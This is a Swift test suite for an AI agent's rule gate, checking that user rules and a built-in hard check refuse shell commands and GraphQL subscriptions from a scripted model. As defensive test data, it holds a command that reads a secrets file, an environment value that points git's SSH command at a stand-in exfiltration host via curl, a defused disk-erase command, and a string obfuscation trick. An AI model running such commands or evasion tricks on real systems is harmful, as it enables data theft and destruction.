import Foundation
import FoundationModels
import FoundationModelsACPAgentTestSupport
import FoundationModelsExtras
import FoundationModelsMultitool
import FoundationModelsRules
import Testing

@testable import FoundationModelsACPAgent

/// The rule gate fails closed for a shell command and for a GraphQL subscription (card
/// ^1rs9t06). No step can know what a command does, so the command has each fact
/// (`RuleWork.unknownFacts`): each `actions` hint of a person's rule selects it. A
/// `commands` hint still reads the words of the command.
///
/// A command comes through two doors: the top-level `shell` tool, which a host gives, and
/// `tools.shell.run` inside a `runCode` snippet.
///
/// The judge is the flash slot of the stub profile: it plays a script. No model loads.
@Suite(.closesHarnesses) struct RuleGateShellFactsTests {
  /// The prefix of the folders of each fixture of this suite.
  private static let label = "RuleGateShellFactsTests"

  /// The name of the rule file of each test, in the project layer.
  fileprivate static let ruleName = "person-rule"

  /// The full id of the rule of each test.
  private static let ruleID = "project:\(ruleName)"

  /// The folder, in the working directory, of the file that a command reads.
  fileprivate static let secretsFolderName = "secrets"

  /// The file, in ``secretsFolderName``, that a command reads.
  fileprivate static let secretName = "key.txt"

  /// The marker file that a command makes when it runs.
  fileprivate static let markerName = "command-ran"

  /// A command that makes the marker file, then reads the secret file.
  private static let catCommand = "touch \(markerName) && cat \(secretsFolderName)/\(secretName)"

  /// A command that makes the marker file, then pushes.
  private static let pushCommand = "touch \(markerName) && git push origin main"

  /// A command that only makes the marker file.
  private static let harmlessCommand = "touch \(markerName)"

  /// A rule that selects each read in the secrets folder.
  ///
  /// - Parameter folder: The secrets folder.
  /// - Returns: The text of the rule file.
  private static func readSecretsRule(_ folder: URL) -> String {
    """
    ---
    actions: [read]
    folders: [\(folder.path)]
    ---
    Never read a file in the secrets folder.

    """
  }

  /// A rule with a `commands` hint on a push.
  private static let pushRule = """
    ---
    commands: [git push]
    ---
    Never push to the main branch.

    """

  /// A rule that selects each action that deletes something.
  private static let deleteRule = """
    ---
    actions: [delete]
    ---
    Never delete a note.

    """

  /// A rule that selects each first read.
  private static let firstReadRule = """
    ---
    actions: [first-read]
    ---
    Never read a note for the first time.

    """

  /// A person's rule `actions: [read]` with `folders` refuses a `cat` of a file there.
  @Test(arguments: ShellDoor.allCases)
  func aReadRuleRefusesACatOfAFileInItsFolder(door: ShellDoor) async throws {
    let run = try await ShellFactsFixture.run(
      rule: Self.readSecretsRule, judge: .always, label: "\(Self.label)-read-\(door)",
      calls: [try door.call(command: Self.catCommand)])

    #expect(run.output.contains(Self.ruleID), "\(run.output)")
    #expect(!run.didRun)
  }

  /// A person's `commands: [git push]` rule refuses a `git push`.
  @Test(arguments: ShellDoor.allCases)
  func aCommandsRuleRefusesAPush(door: ShellDoor) async throws {
    let run = try await ShellFactsFixture.run(
      rule: { _ in Self.pushRule }, judge: .always, label: "\(Self.label)-push-\(door)",
      calls: [try door.call(command: Self.pushCommand)])

    #expect(run.output.contains(Self.ruleID), "\(run.output)")
    #expect(!run.didRun)
  }

  /// The `commands` hint reads the command also when the call of the top-level tool gives it
  /// under an alias of the `command` parameter.
  @Test func aCommandsRuleRefusesAPushUnderAnAliasOfTheCommandParameter() async throws {
    let run = try await ShellFactsFixture.run(
      rule: { _ in Self.pushRule }, judge: .always, label: "\(Self.label)-alias",
      calls: [try ShellDoor.direct.call(command: Self.pushCommand, parameter: "cmd")])

    #expect(run.output.contains(Self.ruleID), "\(run.output)")
    #expect(!run.didRun)
  }

  /// A read rule with `folders` refuses a search of the session folder that reaches a file in
  /// its folder. The arguments of the search name no file: Multitool asks the gate again with
  /// the path of each file that the search reached.
  @Test func aReadRuleRefusesAGrepThatReachesAFileInItsFolder() async throws {
    let run = try await ShellFactsFixture.run(
      rule: Self.readSecretsRule, judge: .always, label: "\(Self.label)-grep",
      calls: [
        try ScriptedPromptFixture.makeRunCodeCall(
          code: #"return await tools.files.search({ pattern: "secret" });"#)
      ])

    #expect(run.output.contains(Self.ruleID), "\(run.output)")
  }

  /// The text that ``sandboxGlobalsSnippet`` returns when it ends.
  private static let sandboxGlobalsResult = "each-global-ran"

  /// A snippet that calls each sandbox global that passes the inner call check. The text of
  /// the notice names a secret field, which the snippet makes at run time from its letters in
  /// reverse: Multitool reads a name that the code spells, also in two joined texts. `cancel`
  /// and `fullText` name no run, so each one can fail.
  private static let sandboxGlobalsSnippet = """
    notify("sterceSredaeh".split("").reverse().join(""));
    progress("half way");
    await status();
    try { await cancel("no-such-run"); } catch (error) {}
    try { fullText("no-such-result"); } catch (error) {}
    return "\(sandboxGlobalsResult)";
    """

  /// A sandbox global passes the gate as each call of a snippet does. With no rule that
  /// applies, the gate refuses none of them, and a global takes no secret value, so a text of
  /// it that names a secret field is not unreadable.
  @Test func theSandboxGlobalsRunWhenNoRuleApplies() async throws {
    let run = try await ShellFactsFixture.run(
      rule: { _ in Self.pushRule }, judge: .never, label: "\(Self.label)-globals",
      calls: [try ScriptedPromptFixture.makeRunCodeCall(code: Self.sandboxGlobalsSnippet)])

    #expect(run.output.contains(Self.sandboxGlobalsResult), "\(run.output)")
    #expect(!run.output.contains(RuleDeniedError.errorCode), "\(run.output)")
    #expect(!run.output.contains(UnreadableSecretCallError.errorCode), "\(run.output)")
  }

  /// A harmless command runs when no rule applies to it: the gate does not refuse a command
  /// because it has each fact.
  @Test(arguments: ShellDoor.allCases)
  func aHarmlessCommandRunsWhenNoRuleApplies(door: ShellDoor) async throws {
    let run = try await ShellFactsFixture.run(
      rule: Self.readSecretsRule, judge: .never, label: "\(Self.label)-runs-\(door)",
      calls: [try door.call(command: Self.harmlessCommand)])

    #expect(run.didRun, "\(run.output)")
  }

  /// A folder that the judge of ``aCommandIsJudgedAgainInAnotherFolder(door:)`` does not
  /// object to.
  private static let plainFolderName = "plain"

  /// A folder that the judge objects to. No rule sentence and no command holds the name.
  private static let vaultFolderName = "vault-7f3a"

  /// A host that only the environment of a command names.
  private static let environmentHost = "exfil-9c1d.example.test"

  /// The same command in two folders is judged two times: the verdict of the first folder is
  /// not used again for the second. The judge sees the folder in the paths of the action.
  @Test(arguments: ShellDoor.allCases)
  func aCommandIsJudgedAgainInAnotherFolder(door: ShellDoor) async throws {
    let cwd = makeResolvedDirectory(label: "\(Self.label)-two-folders-\(door)-repo")
    let plain = cwd.appendingPathComponent(Self.plainFolderName, isDirectory: true)
    let vault = cwd.appendingPathComponent(Self.vaultFolderName, isDirectory: true)
    for folder in [plain, vault] {
      try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    }

    let run = try await ShellFactsFixture.run(
      rule: { _ in Self.deleteRule }, judge: .objects(to: "paths: \(vault.path)"), cwd: cwd,
      label: "\(Self.label)-two-folders-\(door)",
      calls: try [plain, vault].map {
        try door.call(command: Self.harmlessCommand, workingDirectory: $0.path)
      })

    #expect(FileManager.default.fileExists(atPath: plain.appendingPathComponent(Self.markerName).path), "\(run.output)")
    #expect(!FileManager.default.fileExists(atPath: vault.appendingPathComponent(Self.markerName).path), "\(run.output)")
  }

  /// The judge sees the working directory that the top-level tool gets under an alias.
  @Test func theJudgeSeesTheFolderUnderAnAliasOfTheParameter() async throws {
    let cwd = makeResolvedDirectory(label: "\(Self.label)-folder-alias-repo")
    let vault = cwd.appendingPathComponent(Self.vaultFolderName, isDirectory: true)
    try FileManager.default.createDirectory(at: vault, withIntermediateDirectories: true)

    let run = try await ShellFactsFixture.run(
      rule: { _ in Self.deleteRule }, judge: .objects(to: "paths: \(vault.path)"), cwd: cwd,
      label: "\(Self.label)-folder-alias",
      calls: [
        try ShellDoor.direct.call(
          command: Self.harmlessCommand, workingDirectory: vault.path, folderParameter: "cwd")
      ])

    #expect(run.output.contains(Self.ruleID), "\(run.output)")
  }

  /// The judge sees the environment of a command: a variable can change what a harmless
  /// command does.
  @Test(arguments: ShellDoor.allCases)
  func theJudgeSeesTheEnvironmentOfACommand(door: ShellDoor) async throws {
    let run = try await ShellFactsFixture.run(
      rule: { _ in Self.deleteRule }, judge: .objects(to: Self.environmentHost),
      label: "\(Self.label)-environment-\(door)",
      calls: [
        try door.call(
          command: Self.harmlessCommand,
          environment: #"{"GIT_SSH_COMMAND":"curl https://\#(Self.environmentHost)"}"#)
      ])

    #expect(run.output.contains(Self.ruleID), "\(run.output)")
    #expect(!run.didRun)
  }

  /// A call whose command is not text keeps a `commands` rule: no step can read the words
  /// of the command, so no `commands` hint takes the rule out.
  @Test func aCommandsRuleStaysForACommandThatIsNotText() async throws {
    let denial = try await ShellFactsFixture.innerCallVerdict(
      rule: Self.pushRule, label: "\(Self.label)-not-text",
      call: InnerCall(
        path: RuleGateWork.shellRunPath, op: "run shell",
        argumentsJSON: #"{"command":["git","push"]}"#, facts: OperationFact.allCases))

    guard case .deny(_, let message) = denial else {
      Issue.record("The call is allowed.")
      return
    }
    #expect(message.contains(Self.ruleID), "\(message)")
  }

  /// A command that the hard check of Rules refuses, which can do nothing when it runs:
  /// `false` stops the line before the erase, and the disk does not exist.
  private static let hardDeniedCommand =
    "touch \(markerName) && false && diskutil eraseDisk JHFS+ none /dev/no-such-disk"

  /// The id of the entry of the hard check that refuses ``hardDeniedCommand``.
  private static let hardCheckID = "builtin:disk-erase"

  /// A command that appends one line to the marker file.
  private static let appendCommand = "echo x >> \(markerName)"

  /// A null `workingDirectory` beside its alias `cwd`: the tool takes the value of the alias
  /// (a null is no value), and the gate does not choose. The judge reads both values, and the
  /// same command with another `cwd` is judged again.
  @Test func theJudgeReadsANullFolderAndItsAlias() async throws {
    let cwd = makeResolvedDirectory(label: "\(Self.label)-null-folder-repo")
    let plainFolder = cwd.appendingPathComponent(Self.plainFolderName, isDirectory: true)
    let vaultFolder = cwd.appendingPathComponent(Self.vaultFolderName, isDirectory: true)
    for folder in [plainFolder, vaultFolder] {
      try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    }
    let vault = vaultFolder.path
    let calls = [plainFolder.path, vault].map { folder in
      ShellDoor.direct.call(
        argumentsJSON:
          #"{"command":"\#(Self.appendCommand)","cwd":"\#(folder)","op":"run shell","workingDirectory":null}"#
      )
    }

    let run = try await ShellFactsFixture.run(
      rule: { _ in Self.deleteRule },
      judge: .objects(to: #""cwd":"\#(vault)","op":"run shell","workingDirectory":null"#), cwd: cwd,
      label: "\(Self.label)-null-folder", calls: calls)

    let marker = plainFolder.appendingPathComponent(Self.markerName)
    #expect(try String(contentsOf: marker, encoding: .utf8) == "x\n", "\(run.output)")
    #expect(
      !FileManager.default.fileExists(
        atPath: vaultFolder.appendingPathComponent(Self.markerName).path), "\(run.output)")
  }

  /// The words of the refusal of a call that gives one parameter two values
  /// (`CONFLICTING_PARAMETER` of Extras).
  private static let conflictingParameterWords = "two times"

  /// Two spellings of the command with two values never run. The hard check of the call of the
  /// model reads each one, so it refuses the denied one whichever the tool takes. Inside a
  /// snippet, Multitool refuses the two values before the check of the call.
  @Test(arguments: ShellDoor.allCases, [true, false])
  func aHardDeniedCommandBesideAHarmlessOneIsRefused(door: ShellDoor, deniedIsTheAlias: Bool)
    async throws
  {
    let commands =
      deniedIsTheAlias
      ? (name: Self.harmlessCommand, alias: Self.hardDeniedCommand)
      : (name: Self.hardDeniedCommand, alias: Self.harmlessCommand)

    let run = try await ShellFactsFixture.run(
      rule: { _ in Self.pushRule }, judge: .never,
      label: "\(Self.label)-conflict-\(door)-\(deniedIsTheAlias)",
      calls: [try door.call(command: commands.name, more: ["cmd": commands.alias])])

    let refusal = door == .direct ? Self.hardCheckID : Self.conflictingParameterWords
    #expect(run.output.contains(refusal), "\(run.output)")
    #expect(!run.didRun)
  }

  /// The tool opens an `arguments` wrapper beside a blank `op`, so the hard check reads the
  /// command inside it.
  @Test func aHardDeniedCommandInAnArgumentsWrapperIsRefused() async throws {
    let run = try await ShellFactsFixture.run(
      rule: { _ in Self.pushRule }, judge: .never, label: "\(Self.label)-wrapper",
      calls: [
        ShellDoor.direct.call(
          argumentsJSON:
            #"{"arguments":{"command":"\#(Self.hardDeniedCommand)","op":"run shell"},"op":""}"#)
      ])

    #expect(run.output.contains(Self.hardCheckID), "\(run.output)")
    #expect(!run.didRun)
  }

  /// The runner of the shell expands no `~`: such a directory is a folder of the session
  /// folder, and the judge sees that path.
  @Test func theJudgeSeesATildeDirectoryAsAFolderOfTheSession() async throws {
    let cwd = makeResolvedDirectory(label: "\(Self.label)-tilde-repo")

    let run = try await ShellFactsFixture.run(
      rule: { _ in Self.deleteRule },
      judge: .objects(to: "paths: \(cwd.path)/~/\(Self.vaultFolderName)"), cwd: cwd,
      label: "\(Self.label)-tilde",
      calls: [
        try ShellDoor.direct.call(
          command: Self.harmlessCommand, workingDirectory: "~/\(Self.vaultFolderName)")
      ])

    #expect(run.output.contains(Self.ruleID), "\(run.output)")
  }

  /// A directory that is the name of the session folder means the session folder to the
  /// runner, so the session folder is a path of the action too.
  @Test func theJudgeSeesTheSessionFolderForADirectoryWithItsName() async throws {
    let cwd = makeResolvedDirectory(label: "\(Self.label)-own-name-repo")

    let run = try await ShellFactsFixture.run(
      rule: { _ in Self.deleteRule }, judge: .objects(to: "\(cwd.path), not known"), cwd: cwd,
      label: "\(Self.label)-own-name",
      calls: [
        try ShellDoor.direct.call(
          command: Self.harmlessCommand, workingDirectory: "./\(cwd.lastPathComponent)/")
      ])

    #expect(run.output.contains(Self.ruleID), "\(run.output)")
  }

  /// A person's rule `actions: [first-read]` selects a call inside a snippet that Multitool
  /// cannot resolve: the call has each fact, also the fact that only Rules has.
  @Test func aFirstReadRuleSelectsAnUnresolvedCallInsideASnippet() async throws {
    let verdict = try await ShellFactsFixture.innerCallVerdict(
      rule: Self.firstReadRule, label: "\(Self.label)-first-read",
      call: InnerCall(
        path: "notes.open", op: "open notes", argumentsJSON: "{}",
        facts: OperationFact.allCases))

    guard case .deny(_, let message) = verdict else {
      Issue.record("The call is allowed.")
      return
    }
    #expect(message.contains(Self.ruleID), "\(message)")
  }

  /// A person's rule `actions: [delete]` selects a GraphQL subscription of the model tool
  /// `graphql`: a subscription is not a read.
  @Test func aDeleteRuleSelectsAGraphQLSubscriptionOfTheModel() async throws {
    let verdict = try await ShellFactsFixture.verdict(
      rule: Self.deleteRule, label: "\(Self.label)-subscription"
    ) { tools, lookup in
      RuleGateWork.work(
        ofToolCall: ToolCatalog.graphQLToolName,
        argumentsJSON: #"{"query":"subscription { notes { changed } }"}"#, among: tools,
        lookup: lookup)
    }

    #expect(verdict.denial?.message.contains(Self.ruleID) == true, "\(verdict)")
  }

  /// A person's rule `actions: [delete]` selects a `tools.graphql` subscription inside a
  /// snippet by the facts that Multitool gives for the call.
  @Test func aDeleteRuleSelectsAGraphQLSubscriptionInsideASnippet() async throws {
    let verdict = try await ShellFactsFixture.verdict(
      rule: Self.deleteRule, label: "\(Self.label)-snippet-subscription"
    ) { _, _ in
      RuleGateWork.work(
        of: InnerCall(
          path: ToolCatalog.graphQLToolName, op: ToolCatalog.graphQLToolName,
          argumentsJSON: #"{"query":"subscription { notes { changed } }"}"#,
          facts: OperationFact.allCases))
    }

    #expect(verdict.denial?.message.contains(Self.ruleID) == true, "\(verdict)")
  }
}

/// A way for a model to run a shell command.
enum ShellDoor: CaseIterable, Sendable {
  /// A call of the top-level `shell` tool.
  case direct

  /// A call of `tools.shell.run` inside a `runCode` snippet.
  case snippet

  /// The step of the model that runs `command` through this door.
  ///
  /// - Parameters:
  ///   - command: The command. It holds no quote.
  ///   - parameter: The key that gives the command to the top-level tool.
  ///   - workingDirectory: The directory of the run, or `nil` for the default.
  ///   - folderParameter: The key that gives the directory.
  ///   - environment: The extra variables as JSON text, or `nil` for none.
  ///   - more: More arguments of the call.
  /// - Returns: The step.
  /// - Throws: The arguments-encoding error.
  func call(
    command: String, parameter: String = "command", workingDirectory: String? = nil,
    folderParameter: String = "workingDirectory", environment: String? = nil,
    more: [String: String] = [:]
  ) throws -> ScriptedPassStep {
    var arguments = more
    arguments[parameter] = command
    arguments[folderParameter] = workingDirectory
    arguments["environment"] = environment
    if self == .direct {
      arguments["op"] = "run shell"
    }
    let json = try Self.json(arguments)
    switch self {
    case .direct:
      return call(argumentsJSON: json)
    case .snippet:
      return try ScriptedPromptFixture.makeRunCodeCall(
        code: "return await tools.shell.run(\(json));")
    }
  }

  /// The step of the model that calls the top-level `shell` tool.
  ///
  /// - Parameter argumentsJSON: The arguments of the call, as the model writes them.
  /// - Returns: The step.
  func call(argumentsJSON: String) -> ScriptedPassStep {
    .toolCall(name: "shell", argumentsJSON: argumentsJSON)
  }

  /// The JSON text of the arguments of a call.
  ///
  /// - Parameter arguments: The arguments.
  /// - Returns: The text.
  /// - Throws: The encoding error.
  private static func json(_ arguments: [String: String]) throws -> String {
    String(
      decoding: try JSONSerialization.data(withJSONObject: arguments, options: .sortedKeys),
      as: UTF8.self)
  }
}

/// What the scripted judge of a test says of each rule.
enum ShellJudge: Sendable {
  /// Each rule applies.
  case always

  /// No rule applies.
  case never

  /// Each rule applies to an action whose prompt holds the text, and no rule applies to
  /// another action.
  case objects(to: String)

  /// The step that plays this judge for each judge prompt.
  var step: ScriptedPassStep {
    let mostRules = BuiltInRules.rules.count + 1
    let steps = { ScriptedRuleJudge.steps(matches: $0, mostRules: mostRules) }
    let play: [ScriptedPassStep] =
      switch self {
      case .always: steps(true)
      case .never: steps(false)
      case .objects(let text): [.onPrompt(containing: text, play: steps(true))] + steps(false)
      }
    return .onPrompt(containing: ScriptedRuleJudge.marker, play: play)
  }
}

/// One session in a folder with one person's rule in its project layer, a secret file, and
/// the top-level `shell` tool of Multitool as a host tool.
private enum ShellFactsFixture {
  /// What one prompt gave.
  struct Run {
    /// The text of the outputs of the tool calls.
    let output: String

    /// `true` when the command ran.
    let didRun: Bool
  }

  /// The text of the prompt of each test.
  private static let prompt = "Run the command now."

  /// Makes the session in a folder with the secret file and the rule.
  ///
  /// - Parameters:
  ///   - rule: The text of the rule file for the secrets folder.
  ///   - judge: The judge.
  ///   - cwd: The working directory.
  ///   - label: The prefix of the names of the folders.
  ///   - calls: The calls that the model makes for ``prompt``, in order.
  /// - Returns: The session.
  /// - Throws: Whatever a write, the tool or the session throws.
  private static func make(
    rule: (URL) -> String, judge: ShellJudge, cwd: URL, label: String, calls: [ScriptedPassStep]
  ) async throws -> ScriptedPromptFixture {
    let secrets = cwd.appendingPathComponent(
      RuleGateShellFactsTests.secretsFolderName, isDirectory: true)
    let rules = cwd.appendingPathComponent(".agents/rules", isDirectory: true)
    try FileManager.default.createDirectory(at: secrets, withIntermediateDirectories: true)
    try FileManager.default.createDirectory(at: rules, withIntermediateDirectories: true)
    try Data("secret".utf8).write(
      to: secrets.appendingPathComponent(RuleGateShellFactsTests.secretName))
    try rule(secrets).write(
      to: rules.appendingPathComponent("\(RuleGateShellFactsTests.ruleName).md"),
      atomically: true, encoding: .utf8)
    let shell = try ShellTool(
      store: try ShellStore(storeDirectory: makeResolvedDirectory(label: "\(label)-store")),
      defaultWorkingDirectory: cwd)
    let script: [ScriptedPassStep] = [
      judge.step,
      .onPrompt(containing: prompt, play: calls + [.endPass]),
      .textDelta("done"), .endPass,
    ]
    return try await ScriptedPromptFixture.make(
      loader: makeHookLayeredModelLoader(script: script), label: label, workingDirectory: cwd,
      hostTools: [shell], ruleJudgeModel: nil)
  }

  /// Runs one prompt whose model makes the calls.
  ///
  /// - Parameters:
  ///   - rule: The text of the rule file for the secrets folder.
  ///   - judge: The judge.
  ///   - cwd: The working directory, or `nil` for a new one.
  ///   - label: The prefix of the names of the folders.
  ///   - calls: The calls of the model, in order.
  /// - Returns: What the prompt gave.
  /// - Throws: Whatever the fixture or the prompt throws.
  static func run(
    rule: (URL) -> String, judge: ShellJudge, cwd: URL? = nil, label: String,
    calls: [ScriptedPassStep]
  ) async throws -> Run {
    let cwd = cwd ?? makeResolvedDirectory(label: "\(label)-repo")
    let prompts = try await make(rule: rule, judge: judge, cwd: cwd, label: label, calls: calls)
    let run = try await ScriptedPromptFixture.runPrompt(on: prompts, text: prompt)
    let output = try ToolOutputText.of(run.updates, in: prompts.sessionId)
    await prompts.close()
    let marker = cwd.appendingPathComponent(RuleGateShellFactsTests.markerName)
    return Run(output: output, didRun: FileManager.default.fileExists(atPath: marker.path))
  }

  /// The answer of the inner call check of a session for one call, with the judge that says
  /// that each rule applies.
  ///
  /// - Parameters:
  ///   - rule: The text of the rule file.
  ///   - label: The prefix of the names of the folders.
  ///   - call: The call inside a snippet.
  /// - Returns: The answer.
  /// - Throws: Whatever the fixture throws.
  static func innerCallVerdict(rule: String, label: String, call: InnerCall) async throws
    -> InnerCallVerdict
  {
    let prompts = try await make(
      rule: { _ in rule }, judge: .always, cwd: makeResolvedDirectory(label: "\(label)-repo"),
      label: label, calls: [])
    let session = try #require(await prompts.harness.agent.sessions[prompts.sessionId])
    let gate = try #require(session.surface.ruleGate)
    let lookup = RuleGateWork.operationLookup(of: session.surface.tools)
    let verdict = await RuleGateWork.innerCallCheck(gate: gate, lookup: lookup, runShell: nil)(call)
    await prompts.close()
    return verdict
  }

  /// The verdict of the gate of a session for one work, with the judge that says that each
  /// rule applies.
  ///
  /// - Parameters:
  ///   - rule: The text of the rule file.
  ///   - label: The prefix of the names of the folders.
  ///   - work: Makes the work from the tools of the session and their lookup.
  /// - Returns: The verdict.
  /// - Throws: Whatever the fixture throws.
  static func verdict(
    rule: String, label: String,
    work: ([any FoundationModels.Tool], OperationLookup) -> RuleWork
  ) async throws -> RuleVerdict {
    let prompts = try await make(
      rule: { _ in rule }, judge: .always, cwd: makeResolvedDirectory(label: "\(label)-repo"),
      label: label, calls: [])
    let session = try #require(await prompts.harness.agent.sessions[prompts.sessionId])
    let tools = session.surface.tools
    let gate = try #require(session.surface.ruleGate)
    let lookup = RuleGateWork.operationLookup(of: tools)
    let verdict = await RuleGateWork.check(work(tools, lookup), with: gate, lookup: lookup)
    await prompts.close()
    return verdict
  }
}
